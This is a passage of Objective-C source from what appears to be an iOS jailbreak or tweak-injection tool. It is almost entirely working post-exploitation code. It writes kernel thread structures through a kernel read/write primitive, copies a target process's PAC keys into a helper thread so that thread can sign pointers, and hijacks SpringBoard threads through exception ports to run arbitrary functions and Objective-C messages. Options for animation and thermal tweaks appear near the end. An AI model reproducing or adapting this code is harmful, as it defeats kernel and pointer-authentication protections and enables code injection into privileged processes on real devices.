                        unlockError = nil;
                        break;
                    }
                    unlockError = RCError(54, [NSString stringWithFormat:
                        @"dummy TRO mutex was not parked safely: value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        liveMutex, owner, flags, tails]);
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        attempt, liveMutex, owner, flags, tails);
                } else {
                    unlockError = attemptError;
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u error=%@",
                        attempt,
                        attemptError.localizedDescription ?: @"unknown");
                }
                usleep(20000);
            }
            if (!observedParkedState) {
                handoffReady = NO;
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=observed value=0x%016llx handoff=0x%016llx",
                    liveMutex, handoffValue);
            }
        }
        // The sleeping helper has set NEEDS_WAKEUP, so clearing its owner is a
        // numeric decrease and cannot use the H18 max carrier.  Cyanide uses a
        // 32-bit exact store here.  Our exact qword carrier transiently clears
        // the qword; it is used only after proving both MCS tails are zero and
        // while the sole helper is asleep on the turnstile.
        if (!handoffReady ||
            !RCWrite64(mutexAddress, handoffValue, &unlockError,
                       @"dummy TRO unlock")) {
            success = NO;
            handoffReady = NO;
            if (error && !*error) *error = unlockError;
        } else {
            uint64_t handoffReadback = 0;
            BOOL readbackMatches = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &handoffReadback, &attemptError,
                             @"dummy TRO unlock readback") &&
                    handoffReadback == handoffValue) {
                    readbackMatches = YES;
                    unlockError = nil;
                    break;
                }
                unlockError = attemptError ?: RCError(54,
                    [NSString stringWithFormat:
                        @"dummy TRO handoff readback mismatch: got=0x%016llx expected=0x%016llx",
                        handoffReadback, handoffValue]);
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock-readback state=retry attempt=%u value=0x%016llx error=%@",
                    attempt, handoffReadback,
                    unlockError.localizedDescription ?: @"unknown");
                usleep(20000);
            }
            if (!readbackMatches) {
                success = NO;
                if (error && !*error) *error = unlockError;
                handoffReady = NO;
            } else {
                if (dummyMutexSafe) *dummyMutexSafe = YES;
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=issued value=0x%016llx",
                    handoffReadback);
            }
        }
        if (helperResumed && handoffReady &&
            !RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            success = NO;
            if (dummyMutexSafe) *dummyMutexSafe = NO;
        }
        if (helperResumed && handoffReady) {
            RCLog(logger, @"RC DUO IO phase=helper-exit state=wait");
            unsigned waitTicks = 0;
            for (; waitTicks < 500; ++waitTicks) {
                if (atomic_load_explicit(&gRCDuoHelperExited,
                                         memory_order_acquire)) break;
                usleep(10000);
            }
            int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                                    memory_order_relaxed);
            BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                      memory_order_acquire);
            if (!helperExited) {
                success = NO;
                if (error && !*error) *error = RCError(54,
                    @"TRO helper did not return within 5 s after unlock");
            } else if (helperResult != KERN_SUCCESS) {
                success = NO;
                if (error && !*error) *error = RCError(54,
                    [NSString stringWithFormat:
                        @"thread_set_exception_ports returned 0x%x",
                        helperResult]);
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=helper-exit state=done result=0x%x wait_ms=%u",
                    helperResult, waitTicks * 10);
            }
        }
        if (handoffReady && success) {
            // A successful helper return is the kernel's completion result.
            // Do not touch the captured TRO again until the target is parked
            // in our exception handler: threads_ro can disappear underneath
            // the multi-second ANE carrier even after an earlier validation.
            RCLog(logger, @"RC DUO ARM COMPLETE helper_result=0x0");
        }
        RCLog(logger, @"RC DUO ARM RELEASED success=%d mutex_safe=%d",
              success, dummyMutexSafe ? *dummyMutexSafe : 0);
    }
    if (helperResumed) {
        usleep(20000);
    } else if (helperPthread &&
               (!dummyMutexSafe || *dummyMutexSafe)) {
        pthread_cancel(helperPthread);
    }
    if (MACH_PORT_VALID(helperMach) &&
        (!dummyMutexSafe || *dummyMutexSafe)) {
        mach_port_deallocate(mach_task_self(), helperMach);
    }
    if (wakeContext) {
        int wakePhase = atomic_load_explicit(&wakeContext->phase,
                                             memory_order_acquire);
        BOOL wakeMayExit = !dummyMutexSafe || *dummyMutexSafe;
        if (wakeMayExit &&
            (wakePhase == RCDuoMutexWakeStarting ||
             wakePhase == RCDuoMutexWakeReady)) {
            atomic_store_explicit(&wakeContext->phase,
                                  RCDuoMutexWakeCancel,
                                  memory_order_release);
            for (unsigned tick = 0; tick < 200; ++tick) {
                wakePhase = atomic_load_explicit(&wakeContext->phase,
                                                 memory_order_acquire);
                if (wakePhase == RCDuoMutexWakeCancelled) break;
                usleep(10000);
            }
        }
        wakePhase = atomic_load_explicit(&wakeContext->phase,
                                         memory_order_acquire);
        if (wakePthread &&
            (wakePhase == RCDuoMutexWakeDone ||
             wakePhase == RCDuoMutexWakeCancelled)) {
            pthread_join(wakePthread, NULL);
            wakeThreadReleased = YES;
        }
        if (wakeThreadReleased) {
            if (MACH_PORT_VALID(wakeMach))
                mach_port_deallocate(mach_task_self(), wakeMach);
            free(wakeContext);
        } else if (wakePthread) {
            RCLog(logger,
                @"RC DUO CLEANUP wake_owner_quarantined=1 phase=%d reboot_required=1",
                wakePhase);
        } else {
            free(wakeContext);
        }
    }
    return success;
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error);
static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error);
static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error);

static void RCInitializePACSigner(RCDuoPACSigner *signer) {
    memset(signer, 0, sizeof(*signer));
    signer->thread = MACH_PORT_NULL;
    signer->exceptionPort = MACH_PORT_NULL;
}

static void RCDestroyPACSigner(RCDuoPACSigner *signer) {
    if (MACH_PORT_VALID(signer->thread)) {
        kern_return_t kr = thread_terminate(signer->thread);
        if (kr != KERN_SUCCESS) {
            fprintf(stderr,
                "RC DUO PAC cleanup quarantined=1 thread_terminate=0x%x\n",
                kr);
            return;
        }
        mach_port_deallocate(mach_task_self(), signer->thread);
    } else if (signer->cooperativeCreated) {
        fprintf(stderr,
            "RC DUO PAC cleanup quarantined=1 unpublished_thread=1\n");
        return;
    }
    RCDestroyPort(signer->exceptionPort);
    free(signer->stack);
    free(signer->cooperative);
    RCInitializePACSigner(signer);
}

/*
 * Prepare a fresh one-shot signer while the target is still running.  The
 * expensive kernel reads, PAC-key transplant, and key readbacks must all
 * happen before SpringBoard is parked.  TH_IN_MACH_EXCEPTION deliberately
 * remains set on the suspended helper so the one post-trap thread_set_state
 * call is Mach-only; RCExecutePACSigner restores the original option before
 * the helper is resumed.
 */
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    RCInitializePACSigner(signer);
    if (![NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-pac-signer-suspended-legacy"])
        return RCPrepareCooperativePACSigner(
            selfTask, ropKey, jopKey, signer, error);
    kern_return_t kr = thread_create(mach_task_self(), &signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(34, @"PAC helper thread_create failed");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) {
        return NO;
    }
    signer->exceptionPort = RCCreateExceptionPort(error);
    if (!MACH_PORT_VALID(signer->exceptionPort)) return NO;
    kr = thread_set_exception_ports(signer->thread, EXC_MASK_BAD_ACCESS,
        signer->exceptionPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(35,
            @"PAC helper thread_set_exception_ports failed");
        return NO;
    }
    signer->stack = calloc(1, 0x4000);
    if (!signer->stack) {
        if (error) *error = RCError(36, @"PAC helper stack allocation failed");
        return NO;
    }
    if ((ropKey | jopKey) == 0) {
        if (error) *error = RCError(56, @"target PAC keys were both zero");
        return NO;
    }
    if (!RCRead64(signer->kernelThread + o->thread_options,
                  &signer->originalOptions, error,
                  @"PAC helper original options") ||
        !RCWrite64(signer->kernelThread + o->thread_options,
                   signer->originalOptions | RCThreadInMachException, error,
                   @"PAC helper TH_IN_MACH_EXCEPTION")) {
        return NO;
    }
    signer->optionsMarked = YES;
    if (!RCWrite64(signer->kernelThread + o->thread_rop_pid, ropKey, error,
                   @"PAC helper ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_jop_pid, jopKey, error,
                   @"PAC helper JOP key")) return NO;
    uint64_t verifiedRopKey = 0;
    uint64_t verifiedJopKey = 0;
    if (!RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &verifiedRopKey, error,
                  @"PAC helper ROP key readback") ||
        !RCRead64(signer->kernelThread + o->thread_jop_pid,
                  &verifiedJopKey, error,
                  @"PAC helper JOP key readback") ||
        verifiedRopKey != ropKey || verifiedJopKey != jopKey) {
        if (error && !*error) *error = RCError(57,
            @"PAC helper key readback did not match the target task");
        return NO;
    }
    return YES;
}

static BOOL RCExecutePACSigner(RCDuoPACSigner *signer,
                               uint64_t first, uint64_t firstModifier,
                               uint64_t second, uint64_t secondModifier,
                               uint64_t *signedFirst, uint64_t *signedSecond,
                               NSError **error) {
    if (signer->cooperative)
        return RCExecuteCooperativePACSigner(
            signer, first, firstModifier, second, secondModifier,
            signedFirst, signedSecond, error);
    if (!MACH_PORT_VALID(signer->thread) ||
        !MACH_PORT_VALID(signer->exceptionPort) || !signer->stack ||
        !signer->kernelThread || !signer->optionsMarked) {
        if (error) *error = RCError(34, @"PAC signer was not fully prepared");
        return NO;
    }
    RCDuoThreadState state = {0};
    mach_msg_type_number_t stateCount = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(signer->thread, ARM_THREAD_STATE64,
        (thread_state_t)&state, &stateCount);
    if (kr != KERN_SUCCESS || stateCount != ARM_THREAD_STATE64_COUNT) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"prepared PAC helper thread_get_state failed: 0x%x count=%u",
            kr, stateCount]);
        return NO;
    }
    state.sp = (uint64_t)(uintptr_t)signer->stack + 0x2000;
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-pac-signer-no-ptrauth-state"])
        state.flags |= UINT32_C(0x1);
    // The thread-state PAC modifier includes the state flags' user
    // diversifier. Signing with a fixed modifier killed run 50 at the gadget
    // PC before it could write either value. Use the SDK setters and a valid
    // return trampoline that deliberately faults at 0x401 after the gadget.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState),
                   "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    void (*gadgetFptr)(void) = RCDuoPACPairGadget;
    void (*trapFptr)(void) = RCDuoPACReturnTrap;
    arm_thread_state64_set_pc_fptr(signedState, gadgetFptr);
    arm_thread_state64_set_lr_fptr(signedState, trapFptr);
    memcpy(&state, &signedState, sizeof(state));
    signer->signedValues[0] = 0;
    signer->signedValues[1] = 0;
    state.x[16] = first & kDuoUserVAMask;
    state.x[17] = firstModifier;
    state.x[20] = second & kDuoUserVAMask;
    state.x[21] = secondModifier;
    state.x[22] = (uint64_t)(uintptr_t)&signer->signedValues[0];
    kr = thread_set_state(signer->thread, ARM_THREAD_STATE64,
        (thread_state_t)&state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"prepared PAC helper thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!RCWrite64(signer->kernelThread +
                       kKRWDuoRemoteCallOffsetsCurrent.thread_options,
                   signer->originalOptions, error,
                   @"PAC helper options restore")) {
        return NO;
    }
    signer->optionsMarked = NO;
    kr = thread_resume(signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(37, @"PAC helper resume failed");
        return NO;
    }
    signer->resumed = YES;
    RCDuoExceptionMessage message = {0};
    if (!RCWaitException(signer->exceptionPort, &message, 3000, error,
                         @"PAC helper")) return NO;
    *signedFirst = signer->signedValues[0];
    *signedSecond = signer->signedValues[1];
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    BOOL validReturnTrap = message.exception == EXC_BAD_ACCESS &&
        message.codeCount >= 2 && message.code[1] == UINT64_C(0x401);
    if (!validReturnTrap ||
        (*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"PAC helper signature mismatch: exception=%u code1=0x%016llx state_count=%u pc=0x%016llx lr=0x%016llx flags=0x%x mem16=0x%016llx mem20=0x%016llx state16=0x%016llx state20=0x%016llx expected16=0x%016llx expected20=0x%016llx",
            message.exception, message.codeCount >= 2 ? message.code[1] : 0,
            message.oldStateCount, message.state.pc, message.state.lr,
            message.state.flags, *signedFirst, *signedSecond,
            message.state.x[16], message.state.x[20],
            strippedFirst, strippedSecond]);
        return NO;
    }
    return YES;
}

static uint64_t RCBlendDiscriminator(uint32_t flags, uint64_t discriminator) {
    return ((uint64_t)flags & UINT64_C(0xff000000)) | discriminator;
}

static void *RCDuoCooperativePACThread(void *rawContext) {
    RCDuoCoopPACContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    for (;;) {
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) != 2)
            __asm__ volatile("yield");
        uint64_t first = atomic_load_explicit(&context->first,
                                               memory_order_relaxed);
        uint64_t firstModifier = atomic_load_explicit(
            &context->firstModifier, memory_order_relaxed);
        uint64_t second = atomic_load_explicit(&context->second,
                                                memory_order_relaxed);
        uint64_t secondModifier = atomic_load_explicit(
            &context->secondModifier, memory_order_relaxed);
        __asm__ volatile(
            "mov x16, %[first]\n"
            "mov x17, %[firstModifier]\n"
            ".long 0xdac10230\n"
            "mov %[first], x16\n"
            "mov x20, %[second]\n"
            "mov x21, %[secondModifier]\n"
            ".long 0xdac102b4\n"
            "mov %[second], x20\n"
            : [first] "+r"(first), [second] "+r"(second)
            : [firstModifier] "r"(firstModifier),
              [secondModifier] "r"(secondModifier)
            : "x16", "x17", "x20", "x21");
        atomic_store_explicit(&context->signedFirst, first,
                              memory_order_relaxed);
        atomic_store_explicit(&context->signedSecond, second,
                              memory_order_relaxed);
        if (context->computeJOPHashes) {
            context->originalJOPHash = RCComputeThreadStateJOPHash(
                &context->originalHashInputs);
            context->redirectedJOPHash = RCComputeThreadStateJOPHash(
                &context->redirectedHashInputs);
        }
        atomic_store_explicit(&context->phase, 3, memory_order_release);
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) == 3)
            __asm__ volatile("yield");
    }
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if ((ropKey | jopKey) == 0) {
        if (error) *error = RCError(56, @"target PAC keys were both zero");
        return NO;
    }
    signer->cooperative = calloc(1, sizeof(*signer->cooperative));
    if (!signer->cooperative) {
        if (error) *error = RCError(87,
            @"cooperative signer context allocation failed");
        return NO;
    }
    pthread_t pthread;
    int createResult = pthread_create(&pthread, NULL,
        RCDuoCooperativePACThread, signer->cooperative);
    if (createResult != 0) {
        if (error) *error = RCError(87,
            @"cooperative signer pthread_create failed");
        return NO;
    }
    pthread_detach(pthread);
    signer->cooperativeCreated = YES;
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&signer->cooperative->phase,
                                 memory_order_acquire) == 1) break;
        usleep(10000);
    }
    signer->thread = atomic_load_explicit(
        &signer->cooperative->threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(signer->thread)) {
        if (error) *error = RCError(87,
            @"cooperative signer thread did not publish its port");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) return NO;
    uint64_t originalRopKey = 0;
    uint64_t verifiedRopKey = 0, verifiedJopKey = 0;
    if (!RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &originalRopKey, error,
                  @"cooperative signer original ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_rop_pid, ropKey,
                   error, @"cooperative signer ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_jop_pid, jopKey,
                   error, @"cooperative signer JOP key") ||
        !RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &verifiedRopKey, error,
                  @"cooperative signer ROP key readback") ||
        !RCRead64(signer->kernelThread + o->thread_jop_pid,
                  &verifiedJopKey, error,
                  @"cooperative signer JOP key readback") ||
        verifiedRopKey != ropKey || verifiedJopKey != jopKey) {
        if (error && !*error) *error = RCError(57,
            @"cooperative signer key readback mismatch");
        return NO;
    }
    /* The PAC keys are loaded on context switch, not by the field stores.
     * Force one stop/resume after the verified transplant so the helper cannot
     * accidentally sign with whichever hardware key happened to be live. */
    kern_return_t switchKR = thread_suspend(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch suspend failed: 0x%x",
            switchKR]);
        return NO;
    }
    switchKR = thread_resume(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch resume failed: 0x%x",
            switchKR]);
        return NO;
    }
    signer->expectDifferent = originalRopKey != ropKey;
    return YES;
}

static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error) {
    return RCExecuteCooperativePACSignerWithJOPHashes(
        signer, first, firstModifier, second, secondModifier,
        NULL, NULL, signedFirst, signedSecond, NULL, NULL, error);
}

static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error) {
    RCDuoCoopPACContext *context = signer->cooperative;
    if (!context || !MACH_PORT_VALID(signer->thread) ||
        atomic_load_explicit(&context->phase, memory_order_acquire) != 1) {
        if (error) *error = RCError(34,
            @"cooperative PAC signer was not prepared");
        return NO;
    }
    BOOL computeJOPHashes = originalHashInputs && redirectedHashInputs &&
        originalJOPHash && redirectedJOPHash;
    if ((originalHashInputs || redirectedHashInputs || originalJOPHash ||
         redirectedJOPHash) && !computeJOPHashes) {
        if (error) *error = RCError(106,
            @"incomplete cooperative JOP hash request");
        return NO;
    }
    atomic_store_explicit(&context->first, first & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->firstModifier, firstModifier,
                          memory_order_relaxed);
    atomic_store_explicit(&context->second, second & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->secondModifier, secondModifier,
                          memory_order_relaxed);
    context->computeJOPHashes = computeJOPHashes;
    if (computeJOPHashes) {
        context->originalHashInputs = *originalHashInputs;
        context->redirectedHashInputs = *redirectedHashInputs;
        context->originalJOPHash = 0;
        context->redirectedJOPHash = 0;
    }
    atomic_store_explicit(&context->phase, 2, memory_order_release);
    for (unsigned tick = 0; tick < 1000; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 3) break;
        usleep(10000);
    }
    if (atomic_load_explicit(&context->phase,
                             memory_order_acquire) != 3) {
        if (error) *error = RCError(58,
            @"cooperative PAC signer did not complete in ten seconds");
        return NO;
    }
    *signedFirst = atomic_load_explicit(&context->signedFirst,
                                        memory_order_acquire);
    *signedSecond = atomic_load_explicit(&context->signedSecond,
                                         memory_order_acquire);
    if (computeJOPHashes) {
        *originalJOPHash = context->originalJOPHash;
        *redirectedJOPHash = context->redirectedJOPHash;
    }
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    uint64_t localSecond = RCLocalPACIA(strippedSecond, secondModifier);
    if ((*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond ||
        (signer->expectDifferent && *signedSecond == localSecond)) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"cooperative PAC signature mismatch: first=0x%016llx second=0x%016llx local_second=0x%016llx target_key_diff=%d",
            *signedFirst, *signedSecond, localSecond,
            signer->expectDifferent]);
        return NO;
    }
    if (computeJOPHashes && (!*originalJOPHash || !*redirectedJOPHash)) {
        if (error) *error = RCError(107,
            @"cooperative JOP hash oracle returned zero");
        return NO;
    }
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    return YES;
}

typedef struct {
    BOOL enabled;
    double openSpeed;
    double closeSpeed;
    BOOL syncHome;
} RCDuoAnimSpeedOptions;

typedef struct {
    BOOL enabled;
    BOOL ios18AppAnimation;
} RCDuoWallpaperZoomOptions;

typedef struct {
    BOOL removeRingShadow;
    BOOL removeHighlights;
    BOOL disableNotificationIconFlyIn;
    BOOL fullBloodedGlass;
    BOOL enableControlCenterAnimations;
} RCDuoGlassCleanupOptions;

typedef struct {
    BOOL disableThermalThrottling;
} RCDuoThermalOptions;

static double RCDuoClampAnimSpeed(double value) {
    if (value != value || value <= 0.0) return 1.0;
    if (value < 0.15) return 0.15;
    if (value > 3.0) return 3.0;
    return value;
}

static BOOL RCDuoTranslateSharedCacheAddress(
    RCDuoPACSigner *signer, uint64_t localAddress,
    BOOL requireImageSlide, uint64_t *targetAddress,
    NSError **error, NSString *label) {
    uint64_t canonical = localAddress & kDuoUserVAMask;
    uint32_t localSlide = signer->localSharedCacheSlide;
    uint32_t targetSlide = signer->targetSharedCacheSlide;
    if (!canonical || localSlide == UINT32_MAX ||
        targetSlide == UINT32_MAX ||
        (localSlide & 0x3fff) != 0 || (targetSlide & 0x3fff) != 0 ||
        canonical < localSlide) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"invalid shared-cache mapping for %@", label]);
        return NO;
    }
    if (requireImageSlide) {
        intptr_t imageSlide = 0;
        if (!RCDyldSlideForAddress(
                (const void *)(uintptr_t)canonical, &imageSlide) ||
            imageSlide < 0 || (uint64_t)imageSlide > UINT32_MAX ||
            (uint32_t)imageSlide != localSlide) {
            if (error) *error = RCError(164, [NSString stringWithFormat:
                @"%@ was not in the expected local shared cache", label]);
            return NO;
        }
    }
    uint64_t translated = canonical - localSlide + targetSlide;
    if (!translated || translated > kDuoUserVAMask) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"translated shared-cache address was invalid for %@", label]);
        return NO;
    }
    *targetAddress = translated;
    return YES;
}

static BOOL RCDuoRemoteDispatch(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t function, const uint64_t *arguments, NSUInteger argumentCount,
    const uint64_t *calleeSavedData, NSUInteger calleeSavedCount,
    uint64_t *result, krw_log_block_t logger, NSError **error,
    NSString *label) {
    if (!*pendingActive || !function || argumentCount > 8 ||
        calleeSavedCount > 10) {
        if (error) *error = RCError(160,
            [NSString stringWithFormat:@"invalid remote dispatch %@", label]);
        return NO;
    }

    uint64_t targetFunction = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            signer, function, YES, &targetFunction, error, label)) {
        return NO;
    }
    RCDuoThreadState state = pending->state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauth =
        (state.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauth) {
        /* The exact x1 kernel's machine-thread flag makes the state converter
         * copy these canonical values without cross-task PAC authentication.
         * The callee's own PACIBSP/RETAB pair signs and authenticates the raw
         * 0x401 LR normally. */
        signedPC = targetFunction;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(signer, targetFunction, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR, error)) {
            return NO;
        }
    }
    state.flags &= ~(RCArmThreadState64IBSignedLR |
                     RCArmThreadState64KernelSignedPC |
                     RCArmThreadState64KernelSignedLR);
    state.pc = signedPC;
    state.lr = signedLR;
    memset(state.x, 0, 8 * sizeof(state.x[0]));
    for (NSUInteger index = 0; index < argumentCount; ++index)
        state.x[index] = arguments[index];
    for (NSUInteger index = 0; index < calleeSavedCount; ++index)
        state.x[19 + index] = calleeSavedData[index];

    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, label, logger, error) ||
        !RCReplyException(pending, &state, error, label)) {
        return NO;
    }
    *pendingActive = NO;

    RCDuoExceptionMessage next = {0};
    if (!RCWaitExceptionLogged(exceptionPort, &next,
                               kRCDuoExceptionWaitTimeoutMs,
                               error, label, logger)) return NO;
    *pending = next;
    *pendingActive = YES;
    BOOL valid = next.exception == EXC_BAD_ACCESS && next.codeCount >= 2 &&
        next.code[1] == UINT64_C(0x401);
    RCLog(logger,
        @"RC DUO CALL call=%@ mode=%@ function=0x%016llx return=0x%016llx exception=%u code1=0x%016llx valid=%d",
        label, noPtrauth ? @"no-ptrauth" : @"signed",
        targetFunction, next.state.x[0], next.exception,
        next.codeCount >= 2 ? next.code[1] : 0, valid);
    if (!valid) {
        RCLog(logger,
            @"RC DUO INVALID_DETAIL call=%@ pc=0x%016llx lr=0x%016llx sp=0x%016llx x1=0x%016llx x2=0x%016llx x16=0x%016llx x17=0x%016llx flags=0x%x",
            label, next.state.pc, next.state.lr, next.state.sp,
            next.state.x[1], next.state.x[2], next.state.x[16],
            next.state.x[17], next.state.flags);
        if (error) *error = RCError(161, [NSString stringWithFormat:
            @"remote call %@ did not reach the return sentinel", label]);
        return NO;
    }
    if (result) *result = next.state.x[0];
    return YES;
}

static uint64_t RCDuoClass(RCDuoPACSigner *signer, const char *name) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
        dlopen("/System/Library/PrivateFrameworks/ControlCenterUI.framework/ControlCenterUI",
               RTLD_NOW);
        dlopen("/System/Library/PrivateFrameworks/ControlCenterUIKit.framework/ControlCenterUIKit",
               RTLD_NOW);
        dlopen("/System/Library/PrivateFrameworks/CoverSheet.framework/CoverSheet",
               RTLD_NOW);
    });
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)objc_getClass(name), NO,
        &target, NULL, [NSString stringWithFormat:@"class:%s", name]);
    return target;
}

static uint64_t RCDuoSelector(RCDuoPACSigner *signer, const char *name) {
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)sel_registerName(name), NO,
        &target, NULL, [NSString stringWithFormat:@"selector:%s", name]);
    return target;
}

static BOOL RCDuoRemoteMessage(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t receiver, const char *selector,
    NSUInteger argumentCount, uint64_t a1, uint64_t a2, uint64_t a3,
    uint64_t a4, uint64_t *result, krw_log_block_t logger,
    NSError **error) {
    uint64_t arguments[6] = {
        receiver, RCDuoSelector(signer, selector), a1, a2, a3, a4,
    };
    if (!arguments[1]) {
        if (error) *error = RCError(165, [NSString stringWithFormat:
            @"selector translation failed for %s", selector]);
        return NO;
    }
    return RCDuoRemoteDispatch(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, objcMsgSend, arguments, 2 + argumentCount,
        NULL, 0, result, logger, error,
        [NSString stringWithFormat:@"objc:%s", selector]);
}

static BOOL RCDuoWriteTargetBytes(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t setjmpFn, uint64_t targetAddress,
    const void *bytes, size_t size, krw_log_block_t logger,
